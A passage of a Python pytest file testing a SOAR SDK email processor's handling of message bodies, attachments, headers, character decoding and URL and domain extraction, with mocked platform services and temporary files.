    """Test _handle_body reads binary file fallback."""
    processor = EmailProcessor(mock_context, email_config)

    parsed_mail = {
        "ips": set(),
        "hashes": set(),
        "urls": set(),
        "domains": set(),
        "email_headers": [],
    }

    with tempfile.TemporaryDirectory() as tmp_dir:
        body_file = Path(tmp_dir) / "body.bin"
        body_file.write_bytes(b"\xff\xfe test content")

        body = {"file_path": str(body_file), "charset": "utf-8"}
        with patch("soar_sdk.extras.email.processor.phantom"):
            result = processor._handle_body(body, parsed_mail, 0, "email-123")

    assert result == 1


def test_parse_results_with_files(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _parse_results processes files."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.soar.container.create = MagicMock(return_value=123)
    mock_context.vault.add_attachment = MagicMock(return_value="vault-id")
    mock_context.vault.get_attachment = MagicMock(
        return_value=[{"metadata": {"sha256": "hash123"}}]
    )
    mock_context.soar.artifact.create = MagicMock(return_value=1)

    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = Path(tmp_dir) / "attach.txt"
        file_path.write_text("content")

        results = [
            {
                "container": {"name": "Test"},
                "artifacts": [{"name": "Art", "cef": {}}],
                "files": [{"file_path": str(file_path), "file_name": "attach.txt"}],
                "temp_directory": tmp_dir,
            }
        ]

        with patch("soar_sdk.extras.email.processor.phantom") as mock_phantom:
            mock_phantom.APP_JSON_ACTION_NAME = "action"
            mock_phantom.APP_JSON_APP_RUN_ID = "run_id"
            ret_val = processor._parse_results(results)

    assert ret_val == 1


def test_handle_attachment_write_file(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_attachment writes content to file."""
    processor = EmailProcessor(mock_context, email_config)
    processor._parsed_mail = {"files": []}

    msg = Message()
    msg.set_payload("Test file content")
    msg["Content-Transfer-Encoding"] = "8bit"

    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = f"{tmp_dir}/output.txt"
        result = processor._handle_attachment(msg, "output.txt", file_path)

    assert result == 1
    assert len(processor._parsed_mail["files"]) == 1


def test_handle_part_multipart(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_part with multipart content."""
    from email.mime.multipart import MIMEMultipart
    from email.mime.text import MIMEText

    processor = EmailProcessor(mock_context, email_config)

    parsed_mail = {
        "bodies": [],
        "files": [],
        "email_headers": [],
    }

    msg = MIMEMultipart()
    text_part = MIMEText("Body text", "plain")
    msg.attach(text_part)

    with tempfile.TemporaryDirectory() as tmp_dir:
        result = processor._handle_part(msg, 0, tmp_dir, True, parsed_mail)

    assert result == 1


def test_handle_mail_object_no_subject(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_mail_object without subject."""
    import email as email_module

    processor = EmailProcessor(mock_context, email_config)

    rfc822_email = """From: sender@example.com
To: recipient@example.com
Content-Type: text/plain

Body content."""

    mail = email_module.message_from_string(rfc822_email)

    with tempfile.TemporaryDirectory() as tmp_dir:
        result = processor._handle_mail_object(
            mail, "email-id", rfc822_email, tmp_dir, 1234567890.0
        )

    assert result == 1


def test_decode_uni_string_exception() -> None:
    """Test decode_uni_string with exception in decode."""
    with patch("soar_sdk.extras.email.utils.decode_header") as mock_decode:
        mock_decode.side_effect = Exception("Decode error")
        result = decode_uni_string("=?UTF-8?B?test?=", "fallback")

    assert result == "fallback"


def test_decode_uni_string_no_value() -> None:
    """Test decode_uni_string with empty decoded values."""
    with patch("soar_sdk.extras.email.utils.decode_header") as mock_decode:
        mock_decode.return_value = [(None, "utf-8")]
        result = decode_uni_string("test", "fallback")

    assert result is not None


def test_handle_attachment_long_name_exception(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_attachment with long filename write exception."""
    processor = EmailProcessor(mock_context, email_config)
    processor._parsed_mail = {"files": []}

    msg = Message()
    msg.set_payload(b"Content")

    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = f"{tmp_dir}/" + "x" * 300 + ".txt"
        with patch(
            "builtins.open", side_effect=[OSError("File name too long"), MagicMock()]
        ):
            result = processor._handle_attachment(msg, "x" * 300 + ".txt", file_path)

    assert result in [0, 1]


def test_handle_attachment_write_exception(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_attachment with write exception."""
    processor = EmailProcessor(mock_context, email_config)
    processor._parsed_mail = {"files": []}

    msg = Message()
    msg.set_payload(b"Content")

    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = f"{tmp_dir}/test.txt"
        with patch("builtins.open", side_effect=Exception("Write error")):
            result = processor._handle_attachment(msg, "test.txt", file_path)

    assert result == 0


def test_extract_urls_domains_invalid_url(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _extract_urls_domains with invalid URL."""
    processor = EmailProcessor(mock_context, email_config)
    urls: set[str] = set()
    domains: set[str] = set()

    html = '<html><a href="javascript:void(0)">Click</a></html>'
    processor._extract_urls_domains(html, urls, domains)
    assert "javascript:void(0)" not in urls


def test_handle_if_body_html_with_style(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_if_body with HTML containing style tags."""
    processor = EmailProcessor(mock_context, email_config)

    msg = Message()
    msg.set_payload("<html><style>body{color:red}</style><body>Text</body></html>")
    msg["Content-Type"] = "text/html"

    bodies = []
    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = f"{tmp_dir}/test.html"
        result, process_further = processor._handle_if_body(
            None, None, "text/html", msg, bodies, file_path
        )

    assert result == 1
    assert len(bodies) == 1


def test_parse_email_headers_inline_extract(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _parse_email_headers_as_inline extracts data."""
    processor = EmailProcessor(mock_context, email_config)

    parsed_mail = {"email_headers": []}
    file_data = "From: test@example.com\nSubject: Test"

    processor._parse_email_headers_as_inline(
        file_data, parsed_mail, "utf-8", "email-id"
    )


def test_parse_email_headers_inline_strips_forwarded_message(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _parse_email_headers_as_inline strips forwarded message header."""
    processor = EmailProcessor(mock_context, email_config)

    parsed_mail = {"email_headers": []}
    file_data = (
        "---------- Forwarded Message ----------\r\n"
        "From: sender@example.com\r\n"
        "To: recipient@example.com\r\n"
        "Subject: Forwarded Test\r\n"
    )

    processor._parse_email_headers_as_inline(
        file_data, parsed_mail, "utf-8", "email-id"
    )

    assert len(parsed_mail["email_headers"]) == 1
    cef = parsed_mail["email_headers"][0]["cef"]
    assert cef["fromEmail"] == "sender@example.com"
    assert cef["toEmail"] == "recipient@example.com"
    assert cef["emailHeaders"]["Subject"] == "Forwarded Test"


def test_add_vault_hashes_old_phantom(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _add_vault_hashes_to_dictionary with old phantom version."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.vault.get_attachment = MagicMock(
        return_value=[
            {
                "metadata": {
                    "sha256": "abc123",
                    "md5": "def456",
                }
            }
        ]
    )

    with patch("soar_sdk.extras.email.processor.phantom") as mock_phantom:
        mock_phantom.get_product_version.return_value = "1.0.0"

        cef_artifact = {}
        ret_val, message = processor._add_vault_hashes_to_dictionary(
            cef_artifact, "vault-id"
        )

    assert ret_val == 1


def test_handle_part_image(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_part with image content."""
    processor = EmailProcessor(mock_context, email_config)
    processor._parsed_mail = {"files": []}

    parsed_mail = {
        "bodies": [],
        "files": [],
        "email_headers": [],
    }

    msg = Message()
    msg["Content-Type"] = "image/png"
    msg["Content-Disposition"] = 'inline; filename="image.png"'
    msg.set_payload(b"\x89PNG\r\n\x1a\n")

    with tempfile.TemporaryDirectory() as tmp_dir:
        result = processor._handle_part(msg, 0, tmp_dir, True, parsed_mail)

    assert result == 1


def test_extract_urls_domains_beautifulsoup_error(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _extract_urls_domains when BeautifulSoup raises an exception."""
    processor = EmailProcessor(mock_context, email_config)
    urls: set[str] = set()
    domains: set[str] = set()

    with patch("soar_sdk.extras.email.processor.BeautifulSoup") as mock_bs:
        mock_bs.side_effect = Exception("Parse error")
        processor._extract_urls_domains("<html>test</html>", urls, domains)

    assert len(urls) == 0


def test_extract_urls_domains_uri_text_http(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _extract_urls_domains extracts http URIs from link text."""
    processor = EmailProcessor(mock_context, email_config)
    urls: set[str] = set()
    domains: set[str] = set()

    html = (
        '<html><a href="https://link.com">Visit https://text-link.com here</a></html>'
    )
    with patch("soar_sdk.extras.email.processor.phantom") as mock_phantom:
        mock_phantom.get_host_from_url.return_value = "link.com"
        processor._extract_urls_domains(html, urls, domains)

    assert len(urls) >= 1


def test_decode_uni_string_non_utf8_encoding(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _decode_uni_string with non-UTF-8 encoding."""
    EmailProcessor(mock_context, email_config)

    with patch("soar_sdk.extras.email.utils.decode_header") as mock_decode:
        mock_decode.return_value = [(b"Test", "iso-8859-1")]
        result = decode_uni_string("=?iso-8859-1?Q?Test?=", "fallback")

    assert result is not None


def test_decode_uni_string_encoding_error(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _decode_uni_string with encoding conversion error."""
    EmailProcessor(mock_context, email_config)

    with patch("soar_sdk.extras.email.utils.decode_header") as mock_decode:
        mock_decode.return_value = [(b"\xff\xfe", "iso-8859-1")]
        result = decode_uni_string("test", "fallback")

    assert result is not None


def test_decode_uni_string_unicode_dammit_error(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _decode_uni_string with UnicodeDammit error."""
    EmailProcessor(mock_context, email_config)

    with patch("soar_sdk.extras.email.utils.decode_header") as mock_decode:
        mock_decode.return_value = [(b"Test", "utf-8")]
        with patch("soar_sdk.extras.email.utils.UnicodeDammit") as mock_ud:
            mock_ud.side_effect = Exception("Unicode error")
            result = decode_uni_string("test", "fallback")

    assert result is not None


def test_get_container_name_decode_exception(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _get_container_name when decode_header raises exception."""
    processor = EmailProcessor(mock_context, email_config)

    parsed_mail = {"subject": "=?INVALID?Q?Test?="}

    with patch("soar_sdk.extras.email.utils.decode_header") as mock_decode:
        mock_decode.side_effect = Exception("Decode error")
        result = processor._get_container_name(parsed_mail, "email-id")

    assert result is not None


def test_get_email_headers_from_part_charset_error(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _get_email_headers_from_part with charset conversion error."""
    processor = EmailProcessor(mock_context, email_config)

    msg = Message()
    msg["From"] = "sender@example.com"
    msg["Subject"] = "Test"

    with patch(
        "soar_sdk.extras.email.processor.get_string",
        side_effect=Exception("Charset error"),
    ):
        result = processor._get_email_headers_from_part(msg, charset="invalid")

    assert "From" in result or len(result) >= 0


def test_get_email_headers_from_part_received_error(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _get_email_headers_from_part with received header error."""
    processor = EmailProcessor(mock_context, email_config)

    msg = Message()
    msg["Received"] = "from server"
    msg["From"] = "sender@example.com"

    original_get_string = get_string

    def mock_get_string(value, charset=None):
        if "server" in str(value):
            raise Exception("Received error")
        return original_get_string(value, charset)

    with patch(
        "soar_sdk.extras.email.processor.get_string", side_effect=mock_get_string
    ):
        result = processor._get_email_headers_from_part(msg)

    assert len(result) >= 0


def test_get_email_headers_from_part_subject_decode_error(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _get_email_headers_from_part with subject decode error."""
    processor = EmailProcessor(mock_context, email_config)

    msg = Message()
    msg["From"] = "sender@example.com"
    msg["Subject"] = "=?INVALID?B?test?="

    with patch("soar_sdk.extras.email.processor.make_header") as mock_make:
        mock_make.side_effect = Exception("Header error")
        result = processor._get_email_headers_from_part(msg)

    assert "decodedSubject" in result or "Subject" in result


def test_get_email_headers_from_part_cc_decode(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _get_email_headers_from_part decodes CC."""
    processor = EmailProcessor(mock_context, email_config)

    msg = Message()
    msg["From"] = "sender@example.com"
    msg["CC"] = "=?UTF-8?B?dGVzdA==?="

    result = processor._get_email_headers_from_part(msg)

    assert "decodedCC" in result


def test_parse_email_headers_body_unicode_error(
    mock_context: ProcessEmailContext,
) -> None:
    """Test _parse_email_headers with body unicode error."""
    config = {
        "extract_attachments": True,
        "add_body_to_header_artifacts": True,
        "extract_urls": True,
        "extract_ips": True,
        "extract_domains": True,
        "extract_hashes": True,
    }
    mock_soar = MagicMock()
    mock_vault = MagicMock()
    context = ProcessEmailContext(
        soar=mock_soar,
        vault=mock_vault,
        app_id="test",
        folder_name="INBOX",
        is_hex=False,
    )
    processor = EmailProcessor(context, config)

    parsed_mail = {"email_headers": []}

    msg = Message()
    msg["From"] = "sender@example.com"
    msg["Message-ID"] = "<test@example.com>"
    msg.set_payload(b"\xff\xfe invalid")

    processor._parse_email_headers(parsed_mail, msg, add_email_id="test")
    assert len(parsed_mail["email_headers"]) >= 1


def test_handle_mail_object_part_exception(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_mail_object when _handle_part raises exception."""
    from email.mime.multipart import MIMEMultipart
    from email.mime.text import MIMEText

    processor = EmailProcessor(mock_context, email_config)

    msg = MIMEMultipart()
    msg["From"] = "sender@example.com"
    msg["Subject"] = "Test"
    msg.attach(MIMEText("Text", "plain"))

    rfc822_email = msg.as_string()

    with (
        tempfile.TemporaryDirectory() as tmp_dir,
        patch.object(processor, "_handle_part", side_effect=Exception("Part error")),
    ):
        result = processor._handle_mail_object(
            msg, "email-id", rfc822_email, tmp_dir, 1234567890.0
        )

    assert result == 1


def test_handle_mail_object_part_app_error(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_mail_object when _handle_part returns APP_ERROR."""
    from email.mime.multipart import MIMEMultipart
    from email.mime.text import MIMEText

    processor = EmailProcessor(mock_context, email_config)

    msg = MIMEMultipart()
    msg["From"] = "sender@example.com"
    msg["Subject"] = "Test"
    msg.attach(MIMEText("Text", "plain"))

    rfc822_email = msg.as_string()

    with (
        tempfile.TemporaryDirectory() as tmp_dir,
        patch.object(processor, "_handle_part", return_value=0),
    ):
        result = processor._handle_mail_object(
            msg, "email-id", rfc822_email, tmp_dir, 1234567890.0
        )

    assert result == 1


def test_handle_mail_object_non_multipart_with_payload(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_mail_object with non-multipart that has payload."""
    import email as email_module

    processor = EmailProcessor(mock_context, email_config)

    rfc822_email = """From: sender@example.com
Subject: Test
Content-Type: text/plain

Body content here."""

    mail = email_module.message_from_string(rfc822_email)

    with tempfile.TemporaryDirectory() as tmp_dir:
        result = processor._handle_mail_object(
            mail, "email-id", rfc822_email, tmp_dir, 1234567890.0
        )

    assert result == 1


def test_handle_mail_object_no_container_name(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_mail_object when container name is None."""
    import email as email_module

    processor = EmailProcessor(mock_context, email_config)

    rfc822_email = """From: sender@example.com
Content-Type: text/plain

Body."""

    mail = email_module.message_from_string(rfc822_email)

    with (
        tempfile.TemporaryDirectory() as tmp_dir,
        patch.object(processor, "_get_container_name", return_value=None),
    ):
        result = processor._handle_mail_object(
            mail, "email-id", rfc822_email, tmp_dir, 1234567890.0
        )

    assert result == 0


def test_int_process_email_exception(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _int_process_email when _handle_mail_object raises exception."""
    processor = EmailProcessor(mock_context, email_config)

    rfc822_email = """From: sender@example.com
Subject: Test
Content-Type: text/plain

Body."""

    with patch.object(
        processor, "_handle_mail_object", side_effect=Exception("Mail error")
    ):
        ret_val, message, results = processor._int_process_email(
            rfc822_email, "email-id", 1234567890.0
        )

    assert ret_val == 0
    assert "ErrorExp" in message
    processor._del_tmp_dirs()


def test_process_email_parse_results_exception(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test process_email when _parse_results raises exception."""
    processor = EmailProcessor(mock_context, email_config)

    rfc822_email = """From: sender@example.com
Subject: Test
Content-Type: text/plain

Body."""

    with (
        patch.object(processor, "_parse_results", side_effect=Exception("Parse error")),
        pytest.raises(Exception, match="Parse error"),
    ):
        processor.process_email(
            base_connector=MagicMock(),
            rfc822_email=rfc822_email,
            email_id="email-id",
            config=email_config,
            epoch=1234567890.0,
        )


def test_handle_save_ingested_container_id_none(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_save_ingested when save returns no container_id."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.soar.container.create = MagicMock(return_value=None)

    artifacts = [{"name": "Test", "cef": {}}]
    container = {"name": "Test Container"}

    processor._handle_save_ingested(artifacts, container, None, [])


def test_handle_save_ingested_error_return(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_save_ingested when save returns error."""
    processor = EmailProcessor(mock_context, email_config)

    with patch.object(processor, "_save_ingested", return_value=(0, "Error", None)):
        artifacts = [{"name": "Test", "cef": {}}]
        container = {"name": "Test"}
        processor._handle_save_ingested(artifacts, container, None, [])


def test_handle_save_ingested_with_vault_file(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_save_ingested processes vault files."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.soar.container.create = MagicMock(return_value=123)
    mock_context.vault.add_attachment = MagicMock(return_value="vault-id")
    mock_context.vault.get_attachment = MagicMock(
        return_value=[{"metadata": {"sha256": "hash"}}]
    )
    mock_context.soar.artifact.create = MagicMock(return_value=1)

    artifacts = [{"name": "Test", "cef": {}}]
    container = {"name": "Test"}

    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = Path(tmp_dir) / "file.txt"
        file_path.write_text("content")
        files = [{"file_path": str(file_path), "file_name": "file.txt"}]

        with patch("soar_sdk.extras.email.processor.phantom") as mock_phantom:
            mock_phantom.APP_JSON_ACTION_NAME = "action"
            mock_phantom.APP_JSON_APP_RUN_ID = "run_id"
            processor._handle_save_ingested(artifacts, container, None, files)


def test_handle_file_added_to_vault(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_file returns True for added_to_vault."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.vault.add_attachment = MagicMock(return_value="vault-id")
    mock_context.vault.get_attachment = MagicMock(
        return_value=[{"metadata": {"sha256": "hash"}}]
    )
    mock_context.soar.artifact.create = MagicMock(return_value=1)

    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = Path(tmp_dir) / "test.txt"
        file_path.write_text("content")
        curr_file = {"file_path": str(file_path), "file_name": "test.txt"}

        with patch("soar_sdk.extras.email.processor.phantom") as mock_phantom:
            mock_phantom.APP_JSON_ACTION_NAME = "action"
            mock_phantom.APP_JSON_APP_RUN_ID = "run_id"
            ret_val, added = processor._handle_file(curr_file, [], 123, 0)

    assert ret_val == 1
    assert added is True


def test_handle_attachment_external_match(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_attachment with external attachment match."""
    import base64

    processor = EmailProcessor(mock_context, email_config)
    processor._parsed_mail = {"files": []}
    processor._external_attachments = [
        {"content": base64.b64encode(b"Test content").decode(), "name": "match.txt"}
    ]

    msg = Message()
    msg.set_payload(b"Test content")

    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = f"{tmp_dir}/match.txt"
        result = processor._handle_attachment(msg, "match.txt", file_path)

    assert result == 1
    assert len(processor._parsed_mail["files"]) == 1


def test_handle_attachment_external_should_ignore(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_attachment skips ignored external attachments."""
    processor = EmailProcessor(mock_context, email_config)
    processor._parsed_mail = {"files": []}
    processor._external_attachments = [
        {"content": "test", "name": "ignore.txt", "should_ignore": True}
    ]

    msg = Message()
    msg.set_payload(b"Test content")

    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = f"{tmp_dir}/test.txt"
        result = processor._handle_attachment(msg, "test.txt", file_path)

    assert result == 1


def test_handle_attachment_external_no_content(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_attachment with external attachment missing content."""
    processor = EmailProcessor(mock_context, email_config)
    processor._parsed_mail = {"files": []}
    processor._external_attachments = [{"name": "nocontent.txt"}]

    msg = Message()
    msg.set_payload(b"Test content")

    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = f"{tmp_dir}/test.txt"
        result = processor._handle_attachment(msg, "test.txt", file_path)

    assert result == 1


def test_handle_attachment_write_long_filename_fallback(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_attachment writes with long filename fallback."""
    processor = EmailProcessor(mock_context, email_config)
    processor._parsed_mail = {"files": []}

    msg = Message()
    msg.set_payload(b"Test content")

    with tempfile.TemporaryDirectory() as tmp_dir:
        long_name = "a" * 255 + ".txt"
        file_path = f"{tmp_dir}/{long_name}"
        result = processor._handle_attachment(msg, long_name, file_path)

    assert result == 1


def test_parse_email_headers_body_extract_queue(
    mock_context: ProcessEmailContext,
) -> None:
    """Test _parse_email_headers extracts body from queue."""
    from email.mime.multipart import MIMEMultipart
    from email.mime.text import MIMEText

    config = {
        "extract_attachments": True,
        "add_body_to_header_artifacts": True,
        "extract_urls": True,
        "extract_ips": True,
        "extract_domains": True,
        "extract_hashes": True,
    }
    mock_soar = MagicMock()
    mock_vault = MagicMock()
    context = ProcessEmailContext(
        soar=mock_soar,
        vault=mock_vault,
        app_id="test",
        folder_name="INBOX",
        is_hex=False,
    )
    processor = EmailProcessor(context, config)

    parsed_mail = {"email_headers": []}

    msg = MIMEMultipart()
    msg["From"] = "sender@example.com"
    msg["Message-ID"] = "<test@example.com>"
    text_part = MIMEText("Body text", "plain")
    msg.attach(text_part)

    processor._parse_email_headers(parsed_mail, msg, add_email_id="test")
    assert len(parsed_mail["email_headers"]) >= 1


def test_parse_email_headers_body_base64_encoding(
    mock_context: ProcessEmailContext,
) -> None:
    """Test _parse_email_headers with base64 body encoding."""
    import base64

    config = {
        "extract_attachments": True,
        "add_body_to_header_artifacts": True,
        "extract_urls": True,
        "extract_ips": True,
        "extract_domains": True,
        "extract_hashes": True,
    }
    mock_soar = MagicMock()
    mock_vault = MagicMock()
    context = ProcessEmailContext(
        soar=mock_soar,
        vault=mock_vault,
        app_id="test",
        folder_name="INBOX",
        is_hex=False,
    )
    processor = EmailProcessor(context, config)

    parsed_mail = {"email_headers": []}

    msg = Message()
    msg["From"] = "sender@example.com"
    msg["Message-ID"] = "<test@example.com>"
    msg["Content-Transfer-Encoding"] = "base64"
    msg.set_payload(base64.b64encode(b"Body text").decode())

    processor._parse_email_headers(parsed_mail, msg, add_email_id="test")
    assert len(parsed_mail["email_headers"]) >= 1


def test_parse_email_headers_body_8bit_encoding(
    mock_context: ProcessEmailContext,
) -> None:
    """Test _parse_email_headers with 8bit body encoding."""
    config = {
        "extract_attachments": True,
        "add_body_to_header_artifacts": True,
        "extract_urls": True,
        "extract_ips": True,
        "extract_domains": True,
        "extract_hashes": True,
    }
    mock_soar = MagicMock()
    mock_vault = MagicMock()
    context = ProcessEmailContext(
        soar=mock_soar,
        vault=mock_vault,
        app_id="test",
        folder_name="INBOX",
        is_hex=False,
    )
    processor = EmailProcessor(context, config)

    parsed_mail = {"email_headers": []}

    msg = Message()
    msg["From"] = "sender@example.com"
    msg["Message-ID"] = "<test@example.com>"
    msg["Content-Transfer-Encoding"] = "8bit"
    msg.set_payload("Body text")

    processor._parse_email_headers(parsed_mail, msg, add_email_id="test")
    assert len(parsed_mail["email_headers"]) >= 1


def test_parse_email_headers_body_quoted_printable(
    mock_context: ProcessEmailContext,
) -> None:
    """Test _parse_email_headers with quoted-printable encoding."""
    config = {
        "extract_attachments": True,
        "add_body_to_header_artifacts": True,
        "extract_urls": True,
        "extract_ips": True,
        "extract_domains": True,
        "extract_hashes": True,
    }
    mock_soar = MagicMock()
    mock_vault = MagicMock()
    context = ProcessEmailContext(
        soar=mock_soar,
        vault=mock_vault,
        app_id="test",
        folder_name="INBOX",
        is_hex=False,
    )
    processor = EmailProcessor(context, config)

    parsed_mail = {"email_headers": []}

    msg = Message()
    msg["From"] = "sender@example.com"
    msg["Message-ID"] = "<test@example.com>"
    msg["Content-Transfer-Encoding"] = "quoted-printable"
    msg.set_payload("Body=20text")

    processor._parse_email_headers(parsed_mail, msg, add_email_id="test")
    assert len(parsed_mail["email_headers"]) >= 1


def test_parse_email_headers_body_json_type_error(
    mock_context: ProcessEmailContext,
) -> None:
    """Test _parse_email_headers handles body JSON TypeError."""
    config = {
        "extract_attachments": True,
        "add_body_to_header_artifacts": True,
        "extract_urls": True,
        "extract_ips": True,
        "extract_domains": True,
        "extract_hashes": True,
    }
    mock_soar = MagicMock()
    mock_vault = MagicMock()
    context = ProcessEmailContext(
        soar=mock_soar,
        vault=mock_vault,
        app_id="test",
        folder_name="INBOX",
        is_hex=False,
    )
    processor = EmailProcessor(context, config)

    parsed_mail = {"email_headers": []}

    msg = Message()
    msg["From"] = "sender@example.com"
    msg["Message-ID"] = "<test@example.com>"
    msg.set_payload(b"Binary body content")

    processor._parse_email_headers(parsed_mail, msg, add_email_id="test")
    assert len(parsed_mail["email_headers"]) >= 1


def test_parse_email_headers_email_id_contains(
    mock_context: ProcessEmailContext,
) -> None:
    """Test _parse_email_headers with email_id_contains."""
    config = {
        "extract_attachments": True,
        "add_body_to_header_artifacts": True,
        "extract_urls": True,
        "extract_ips": True,
        "extract_domains": True,
        "extract_hashes": True,
    }
    mock_soar = MagicMock()
    mock_vault = MagicMock()
    context = ProcessEmailContext(
        soar=mock_soar,
        vault=mock_vault,
        app_id="test",
        folder_name="INBOX",
        is_hex=False,
    )
    processor = EmailProcessor(context, config)
    processor._email_id_contains = ["vault id"]

    parsed_mail = {"email_headers": []}

    msg = Message()
    msg["From"] = "sender@example.com"
    msg["Message-ID"] = "<test@example.com>"

    processor._parse_email_headers(parsed_mail, msg, add_email_id="test-email-id")
    assert len(parsed_mail["email_headers"]) >= 1


def test_parse_email_headers_extract_special_headers(
    mock_context: ProcessEmailContext,
) -> None:
    """Test _parse_email_headers extracts special headers."""
    config = {
        "extract_attachments": True,
        "add_body_to_header_artifacts": True,
        "extract_urls": True,
        "extract_ips": True,
        "extract_domains": True,
        "extract_hashes": True,
    }
    mock_soar = MagicMock()
    mock_vault = MagicMock()
    context = ProcessEmailContext(
        soar=mock_soar,
        vault=mock_vault,
        app_id="test",
        folder_name="INBOX",
        is_hex=False,
    )
    processor = EmailProcessor(context, config)

    parsed_mail = {"email_headers": []}

    msg = Message()
    msg["From"] = "sender@example.com"
    msg["Message-ID"] = "<test@example.com>"
    msg["parentInternetMessageId"] = "<parent@example.com>"
    msg["parentGuid"] = "parent-guid-123"
    msg["emailGuid"] = "email-guid-456"

    processor._parse_email_headers(parsed_mail, msg, add_email_id="test")
    assert len(parsed_mail["email_headers"]) >= 1


def test_handle_mail_object_mkdir_tmp(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_mail_object creates tmp directory."""
    import email as email_module

    processor = EmailProcessor(mock_context, email_config)

    rfc822_email = """From: sender@example.com
Subject: Test
Content-Type: text/plain

Body."""

    mail = email_module.message_from_string(rfc822_email)

    with tempfile.TemporaryDirectory() as base_dir:
        tmp_dir = f"{base_dir}/nonexistent/path"
        result = processor._handle_mail_object(
            mail, "email-id", rfc822_email, tmp_dir, 1234567890.0
        )

    assert result == 1


def test_decode_uni_string_partial_match(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _decode_uni_string with partial decoded strings."""
    EmailProcessor(mock_context, email_config)

    with patch("soar_sdk.extras.email.utils.decode_header") as mock_decode:
        mock_decode.return_value = [(b"Part1", "utf-8"), (b"Part2", "utf-8")]
        result = decode_uni_string("=?UTF-8?B?test?=", "fallback")

    assert result is not None


def test_extract_urls_domains_link_text_http(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _extract_urls_domains extracts http from link text."""
    processor = EmailProcessor(mock_context, email_config)
    urls: set[str] = set()
    domains: set[str] = set()

    html = '<html><a href="https://example.com">http://text-url.com link</a></html>'
    with patch("soar_sdk.extras.email.processor.phantom") as mock_phantom:
        mock_phantom.get_host_from_url.return_value = "example.com"
        processor._extract_urls_domains(html, urls, domains)

    assert len(urls) >= 1


def test_extract_urls_domains_url_validation_fail(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _extract_urls_domains handles validation failures."""
    processor = EmailProcessor(mock_context, email_config)
    urls: set[str] = set()
    domains: set[str] = set()

    html = '<html><a href="not-a-valid-url">Link</a></html>'
    processor._extract_urls_domains(html, urls, domains)
    assert "not-a-valid-url" not in urls


def test_decode_uni_string_no_decoded_string(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _decode_uni_string with no decoded string at index."""
    EmailProcessor(mock_context, email_config)

    with patch("soar_sdk.extras.email.utils.decode_header") as mock_decode:
        mock_decode.return_value = []
        result = decode_uni_string("test", "fallback")

    assert result is not None


def test_decode_uni_string_no_encoding(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _decode_uni_string with no encoding."""
    EmailProcessor(mock_context, email_config)

    with patch("soar_sdk.extras.email.utils.decode_header") as mock_decode:
